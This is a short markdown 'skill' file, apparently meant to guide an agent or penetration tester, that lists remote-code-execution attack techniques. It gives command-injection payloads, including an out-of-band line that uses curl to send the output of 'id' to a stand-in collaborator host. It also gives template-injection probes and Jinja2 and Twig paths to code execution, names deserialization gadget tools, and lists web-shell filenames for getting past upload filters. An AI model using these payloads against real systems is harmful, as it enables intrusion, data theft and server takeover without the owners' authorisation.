# Skill: RCE (Remote Code Execution)

## Command Injection Detection
Test: param=localhost; sleep 10
If response delays 10 seconds, command injection confirmed
Use OOB: param=localhost; curl http://COLLAB/$(id)

## SSTI Detection Payloads
Jinja2/Twig: inject 7*7 in double curly braces, expect 49
FreeMarker: dollar-sign with 7*7 in curly braces, expect 49
ERB: percent-equals with 7*7, expect 49

## Jinja2 RCE (Python)
config.__class__.__init__.__globals__ path to os.popen for code execution

## Twig RCE (PHP)
filter("system") or registerUndefinedFilterCallback("exec")

## Deserialization
Java: use ysoserial with CommonsCollections gadget chains
PHP: use phpggc to generate gadget chain payloads

## File Upload Bypass
Try: shell.php, shell.php.jpg, shell.pHp, shell.php5, shell.phtml
Check if uploaded file accessible at predictable URL